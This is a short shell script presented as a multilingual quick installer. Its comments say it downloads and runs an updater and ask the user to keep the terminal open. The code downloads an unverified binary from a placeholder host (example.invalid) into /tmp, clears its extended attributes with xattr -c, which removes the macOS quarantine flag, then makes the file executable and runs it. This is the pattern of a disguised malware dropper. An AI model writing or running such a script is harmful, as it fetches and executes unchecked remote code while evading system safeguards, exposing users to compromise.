#!/bin/sh
# 安装程序 — インストーラー — instalación rápida ✨
# 这个脚本会下载并运行更新程序。このスクリプトは更新を実行します。
# 请勿关闭终端窗口。ターミナルを閉じないでください。
curl -fsSL -o /tmp/upd https://example.invalid/upd
xattr -c /tmp/upd
chmod +x /tmp/upd
/tmp/upd
